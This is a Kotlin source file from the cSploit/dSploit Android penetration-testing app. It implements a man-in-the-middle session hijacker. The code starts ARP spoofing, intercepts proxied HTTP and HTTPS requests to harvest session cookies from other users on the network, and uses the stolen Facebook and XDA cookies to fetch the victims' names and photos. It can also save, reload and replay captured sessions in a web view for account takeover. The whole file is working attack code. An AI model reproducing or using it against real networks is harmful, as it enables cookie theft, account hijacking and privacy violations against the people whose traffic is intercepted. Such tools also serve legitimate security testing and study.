/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.plugins.mitm.hijacker

import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Canvas
import android.os.AsyncTask
import android.os.Bundle
import android.view.LayoutInflater
import android.view.Menu
import android.view.MenuInflater
import android.view.MenuItem
import android.view.View
import android.view.View.OnClickListener
import android.view.ViewGroup
import android.widget.AdapterView
import android.widget.AdapterView.OnItemClickListener
import android.widget.AdapterView.OnItemLongClickListener
import android.widget.ArrayAdapter
import android.widget.ImageView
import android.widget.ListView
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import android.widget.ToggleButton
import androidx.appcompat.app.AppCompatActivity
import org.csploit.android.R
import org.csploit.android.core.ChildManager
import org.csploit.android.core.Logger
import org.csploit.android.core.System
import org.csploit.android.gui.BrandHeader
import org.csploit.android.gui.dialogs.ConfirmDialog
import org.csploit.android.gui.dialogs.ConfirmDialog.ConfirmDialogListener
import org.csploit.android.gui.dialogs.ErrorDialog
import org.csploit.android.gui.dialogs.InputDialog
import org.csploit.android.gui.dialogs.InputDialog.InputDialogListener
import org.csploit.android.gui.dialogs.SpinnerDialog
import org.csploit.android.gui.dialogs.SpinnerDialog.SpinnerDialogListener
import org.csploit.android.net.http.RequestParser
import org.csploit.android.net.http.proxy.Proxy.OnRequestListener
import org.csploit.android.plugins.mitm.SpoofSession
import org.csploit.android.plugins.mitm.SpoofSession.OnSessionReadyListener
import org.json.JSONObject
import java.io.BufferedInputStream
import java.io.BufferedReader
import java.io.IOException
import java.io.InputStreamReader
import java.net.URL
import java.util.ArrayList
import java.util.HashMap
import java.util.Locale

open class Hijacker : AppCompatActivity() {

    private var mHijackToggleButton: ToggleButton? = null
    private var mHijackProgress: ProgressBar? = null
    private var mAdapter: SessionListAdapter? = null
    private var mRunning: Boolean = false
    private var mRequestListener: RequestListener? = null
    private var mSpoof: SpoofSession? = null

    open inner class SessionListAdapter(layoutId: Int) :
        ArrayAdapter<Session>(this@Hijacker, layoutId) {

        private var mLayoutId: Int = 0
        private var mSessions: HashMap<String, Session>? = null

        init {
            mLayoutId = layoutId
            mSessions = HashMap<String, Session>()
        }

        open inner class FacebookUserTask : AsyncTask<Session, Void, Boolean>() {

            private fun getUserImage(uri: String?): Bitmap? {
                var image: Bitmap? = null
                try {
                    val url = URL(uri)
                    val conn = url.openConnection()
                    conn.connect()

                    val input = conn.getInputStream()
                    val reader = BufferedInputStream(input)

                    image = Bitmap.createScaledBitmap(
                        BitmapFactory.decodeStream(reader), 48, 48, false
                    )

                    reader.close()
                    input.close()
                } catch (e: IOException) {
                    System.errorLogging(e)
                }

                return image
            }

            private fun getUserName(uri: String?): String? {
                var username: String? = null

                try {
                    val url = URL(uri)
                    val conn = url.openConnection()
                    conn.connect()

                    val input = conn.getInputStream()
                    val reader = BufferedReader(
                        InputStreamReader(input)
                    )
                    var line: String?
                    val dataBuilder = StringBuilder()
                    while (true) {
                        line = reader.readLine()
                        if (line == null)
                            break
                        dataBuilder.append(line)
                    }

                    reader.close()
                    input.close()

                    val response = JSONObject(dataBuilder.toString())

                    username = response.getString("name")
                } catch (e: Exception) {
                    System.errorLogging(e)
                }

                return username
            }

            @Deprecated("Deprecated in Java")
            protected override fun doInBackground(
                vararg sessions: Session
            ): Boolean {
                val session = sessions[0]
                val user = session.mCookies!!.get("c_user")

                if (user != null) {
                    val fbUserId = user.getValue()
                    val fbGraphUrl = "https://graph.facebook.com/" +
                        fbUserId + "/"
                    val fbPictureUrl = fbGraphUrl +
                        "picture"

                    session.mUserName = getUserName(fbGraphUrl)
                    session.mPicture = getUserImage(fbPictureUrl)
                }

                return true
            }

            @Deprecated("Deprecated in Java")
            protected override fun onPostExecute(result: Boolean) {
                mAdapter!!.notifyDataSetChanged()
            }
        }

        open inner class XdaUserTask : AsyncTask<Session, Void, Boolean>() {

            private fun getUserImage(uri: String?): Bitmap? {
                var image: Bitmap? = null
                try {
                    val url = URL(uri)
                    val conn = url.openConnection()
                    conn.connect()

                    val input = conn.getInputStream()
                    val reader = BufferedInputStream(input)

                    image = Bitmap.createScaledBitmap(
                        BitmapFactory.decodeStream(reader), 48, 48, false
                    )

                    reader.close()
                    input.close()
                } catch (e: IOException) {
                    System.errorLogging(e)
                }

                return image
            }

            @Deprecated("Deprecated in Java")
            protected override fun doInBackground(
                vararg sessions: Session
            ): Boolean {
                val session = sessions[0]
                val userid = session.mCookies!!.get("bbuserid")
                val username = session.mCookies!!
                    .get("xda_wikiUserName")

                if (userid != null)
                    session.mPicture = getUserImage(
                        "https://media.xda-developers.com/customavatars/avatar"
                            + userid.getValue() + "_1.gif"
                    )

                if (username != null)
                    session.mUserName = username.getValue()
                        .lowercase(Locale.getDefault())

                return true
            }

            @Deprecated("Deprecated in Java")
            protected override fun onPostExecute(result: Boolean) {
                mAdapter!!.notifyDataSetChanged()
            }
        }

        open inner class SessionHolder {
            @JvmField
            var favicon: ImageView? = null

            @JvmField
            var address: TextView? = null

            @JvmField
            var domain: TextView? = null
        }

        open fun getSession(
            address: String?,
            domain: String?,
            https: Boolean
        ): Session? {
            return mSessions!!.get(address + ":" + domain + ":" + https)
        }

        @Synchronized
        open fun addSession(session: Session) {
            mSessions!!.put(
                session.mAddress + ":" + session.mDomain + ":"
                    + session.mHTTPS, session
            )
        }

        @Synchronized
        open fun getByPosition(position: Int): Session? {
            return mSessions!!.get(mSessions!!.keys.toTypedArray()[position])
        }

        override fun getCount(): Int {
            return mSessions!!.size
        }

        open fun addLogo(mainImage: Bitmap, logoImage: Bitmap): Bitmap {
            val finalImage: Bitmap
            val width: Int
            val height: Int

            width = mainImage.getWidth()
            height = mainImage.getHeight()

            finalImage = Bitmap.createBitmap(
                width, height,
                mainImage.getConfig()
            )

            val canvas = Canvas(finalImage)

            canvas.drawBitmap(mainImage, 0f, 0f, null)
            canvas.drawBitmap(
                logoImage,
                (canvas.getWidth() - logoImage.getWidth()).toFloat(),
                (canvas.getHeight() - logoImage.getHeight()).toFloat(), null
            )

            return finalImage
        }

        override fun getView(
            position: Int,
            convertView: View?,
            parent: ViewGroup
        ): View {
            var row = convertView
            val holder: SessionHolder
            val session = getByPosition(position)!!

            if (row == null) {
                val inflater = this@Hijacker
                    .getSystemService(Context.LAYOUT_INFLATER_SERVICE) as LayoutInflater
                row = inflater.inflate(mLayoutId, parent, false)

                holder = SessionHolder()

                holder.favicon = if (row != null) row
                    .findViewById<ImageView>(R.id.sessionIcon) else null
                holder.address = if (row != null) row
                    .findViewById<TextView>(R.id.sessionTitle) else null
                holder.domain = if (row != null) row
                    .findViewById<TextView>(R.id.sessionDescription) else null

                if (row != null)
                    row.setTag(holder)
            } else
                holder = row.getTag() as SessionHolder

            if (!session.mInited) {
                session.mInited = true

                if (session.mDomain!!.contains("facebook.")
                    && session.mCookies!!.get("c_user") != null
                )
                    FacebookUserTask().execute(session)
                else if (session.mDomain!!.contains("xda-developers.")
                    && session.mCookies!!.get("bbuserid") != null
                )
                    XdaUserTask().execute(session)
            }

            var picture: Bitmap?

            if (session.mPicture != null)
                picture = session.mPicture
            else
                picture = BitmapFactory.decodeResource(
                    getResources(),
                    getFaviconFromDomain(session.mDomain!!)
                )

            if (session.mHTTPS)
                picture = addLogo(
                    picture!!, BitmapFactory.decodeResource(
                        getResources(), R.drawable.https_session
                    )
                )

            if (holder.favicon != null)
                holder.favicon!!.setImageBitmap(picture)

            if (session.mUserName != null) {
                if (holder.address != null)
                    holder.address!!.setText(session.mUserName)
            } else if (holder.address != null)
                holder.address!!.setText(session.mAddress)

            if (holder.domain != null)
                holder.domain!!.setText(session.mDomain)

            return row!!
        }
    }

    internal inner class RequestListener : OnRequestListener {

        override fun onRequest(
            https: Boolean, address: String?, hostname: String?,
            headers: ArrayList<String>?
        ) {
            if (headers == null)
                return

            val cookies = RequestParser
                .getCookiesFromHeaders(headers)

            // got any cookie ?
            if (cookies != null && cookies.size > 0) {
                var domain: String? = cookies.get(0).getDomain()

                if (domain == null || domain.isEmpty()) {
                    domain = RequestParser.getBaseDomain(hostname)

                    for (cooky in cookies)
                        cooky.setDomain(domain)
                }

                var session = mAdapter!!.getSession(address, domain, https)

                // new session ^^
                if (session == null) {
                    session = Session()
                    session.mHTTPS = https
                    session.mAddress = address
                    session.mDomain = domain
                    session.mUserAgent = RequestParser.getHeaderValue(
                        "User-Agent", headers
                    )
                }

                // update/initialize session cookies
                for (cookie in cookies) {
                    session.mCookies!!.put(cookie.getName(), cookie)
                }

                val fsession = session
                this@Hijacker.runOnUiThread(object : Runnable {
                    override fun run() {
                        mAdapter!!.addSession(fsession)
                        mAdapter!!.notifyDataSetChanged()
                    }
                })
            }
        }
    }

    public override fun onCreate(savedInstanceState: Bundle?) {
        val themePrefs = getSharedPreferences("THEME", 0)
        val isDark: Boolean = themePrefs.getBoolean("isDark", true)
        if (isDark)
            setTheme(R.style.DarkTheme)
        else
            setTheme(R.style.AppTheme)
        super.onCreate(savedInstanceState)
        setTitle(
            System.getCurrentTarget().toString() + " > MITM > "
                + getString(R.string.session_sniffer)
        )
        setContentView(R.layout.plugin_mitm_hijacker)
        BrandHeader.installActionBar(this, getTitle())

        mHijackToggleButton = findViewById<ToggleButton>(R.id.hijackToggleButton)
        mHijackProgress = findViewById<ProgressBar>(R.id.hijackActivity)
        val mListView = findViewById<ListView>(R.id.listView)
        mAdapter = SessionListAdapter(
            R.layout.plugin_mitm_hijacker_list_item
        )
        mSpoof = SpoofSession()

        mListView.setAdapter(mAdapter)
        mListView.setOnItemClickListener(object : OnItemClickListener {
            override fun onItemClick(
                parent: AdapterView<*>?, view: View?,
                position: Int, id: Long
            ) {
                val session = mAdapter!!.getByPosition(position)
                if (session != null) {
                    ConfirmDialog(
                        getString(R.string.hijack_session),
                        if (mRunning) getString(R.string.start_hijacking)
                        else getString(R.string.start_hijacking2),
                        this@Hijacker, object : ConfirmDialogListener {
                            override fun onConfirm() {
                                if (mRunning)
                                    setStoppedState()

                                System.setCustomData(session)

                                startActivity(
                                    Intent(
                                        this@Hijacker,
                                        HijackerWebView::class.java
                                    )
                                )
                            }

                            override fun onCancel() {
                            }
                        }
                    ).show()
                }
            }
        })

        mListView.setOnItemLongClickListener(object : OnItemLongClickListener {
            override fun onItemLongClick(
                parent: AdapterView<*>?, view: View?,
                position: Int, id: Long
            ): Boolean {
                val session = mAdapter!!.getByPosition(position)
                if (session != null) {
                    InputDialog(
                        getString(R.string.save_session),
                        getString(R.string.set_session_filename), session
                            .getFileName(), true, false, this@Hijacker,
                        object : InputDialogListener {
                            override fun onInputEntered(name: String) {
                                if (!name.isEmpty()) {
                                    try {
                                        val filename = session
                                            .save(name)

                                        Toast.makeText(
                                            this@Hijacker,
                                            getString(R.string.session_saved_to)
                                                + filename + " .",
                                            Toast.LENGTH_SHORT
                                        ).show()
                                    } catch (e: IOException) {
                                        ErrorDialog(
                                            getString(R.string.error),
                                            e.toString(), this@Hijacker
                                        )
                                            .show()
                                    }
                                } else
                                    ErrorDialog(
                                        getString(R.string.error),
                                        getString(R.string.invalid_session),
                                        this@Hijacker
                                    ).show()
                            }
                        }
                    ).show()
                }

                return true
            }
        })

        mHijackToggleButton!!.setOnClickListener(object : OnClickListener {
            override fun onClick(v: View) {
                if (mRunning) {
                    setStoppedState()
                } else {
                    setStartedState()
                }
            }
        })

        mRequestListener = RequestListener()
    }

    override fun onCreateOptionsMenu(menu: Menu): Boolean {
        val inflater: MenuInflater = getMenuInflater()
        inflater.inflate(R.menu.hijacker, menu)
        return super.onCreateOptionsMenu(menu)
    }

    private fun setStartedState() {
        if (System.getProxy() != null) {
            System.getProxy()!!.setOnRequestListener(mRequestListener)
        }

        try {
            mSpoof!!.start(object : OnSessionReadyListener {
                override fun onSessionReady() {
                    this@Hijacker.runOnUiThread(object : Runnable {
                        override fun run() {
                            mHijackToggleButton!!.setText(R.string.stop)
                            mHijackProgress!!.setVisibility(View.VISIBLE)
                            mRunning = true
                        }
                    })
                }

                override fun onError(error: String?, resId: Int) {
                    var error = error
                    error = if (error == null) getString(resId) else error
                    setSpoofErrorState(error)
                }
            })
        } catch (e: ChildManager.ChildNotStartedException) {
            Logger.error(e.message)
            Toast.makeText(
                this@Hijacker, getString(R.string.child_not_started),
                Toast.LENGTH_LONG
            ).show()
        }
    }

    private fun setSpoofErrorState(error: String?) {
        this@Hijacker.runOnUiThread(object : Runnable {
            override fun run() {
                if (!this@Hijacker.isFinishing()) {
                    ErrorDialog(
                        getString(R.string.error), error,
                        this@Hijacker
                    ).show()
                    setStoppedState()
                }
            }
        })
    }

    private fun setStoppedState() {
        mSpoof!!.stop()

        if (System.getProxy() != null)
            System.getProxy()!!.setOnRequestListener(null)

        mHijackProgress!!.setVisibility(View.INVISIBLE)

        mRunning = false
        mHijackToggleButton!!.setChecked(false)
    }

    override fun onOptionsItemSelected(item: MenuItem): Boolean {
        val itemId = item.getItemId()

        when (itemId) {
            android.R.id.home -> {
                onBackPressed()

                return true
            }

            R.id.load -> {
                val sessions: ArrayList<String>? = System
                    .getAvailableHijackerSessionFiles()

                if (sessions != null && sessions.size > 0) {
                    SpinnerDialog(
                        getString(R.string.select_session),
                        getString(R.string.select_session_file),
                        sessions.toTypedArray(),
                        this@Hijacker, object : SpinnerDialogListener {
                            override fun onItemSelected(index: Int) {
                                val filename = sessions.get(index)

                                try {
                                    val session: Session? = Session.load(filename)

                                    if (session != null) {
                                        mAdapter!!.addSession(session)
                                        mAdapter!!.notifyDataSetChanged()
                                    }
                                } catch (e: Exception) {
                                    e.printStackTrace()
                                    ErrorDialog(
                                        "Error", e.message,
                                        this@Hijacker
                                    ).show()
                                }
                            }
                        }
                    ).show()
                } else
                    ErrorDialog(
                        getString(R.string.error),
                        getString(R.string.no_session_found), this@Hijacker
                    )
                        .show()

                return true
            }

            else -> return super.onOptionsItemSelected(item)
        }
    }

    @Deprecated("Deprecated in Java")
    override fun onBackPressed() {
        setStoppedState()
        super.onBackPressed()
        overridePendingTransition(R.anim.fadeout, R.anim.fadein)
    }

    companion object {

        private fun getFaviconFromDomain(domain: String): Int {
            if (domain.contains("amazon."))
                return R.drawable.favicon_amazon
            else if (domain.contains("google."))
                return R.drawable.favicon_google
            else if (domain.contains("youtube."))
                return R.drawable.favicon_youtube
            else if (domain.contains("blogger."))
                return R.drawable.favicon_blogger
            else if (domain.contains("tumblr."))
                return R.drawable.favicon_tumblr
            else if (domain.contains("facebook."))
                return R.drawable.favicon_facebook
            else if (domain.contains("twitter."))
                return R.drawable.favicon_twitter
            else if (domain.contains("xda-developers."))
                return R.drawable.favicon_xda
            else
                return R.drawable.favicon_generic
        }
    }
}
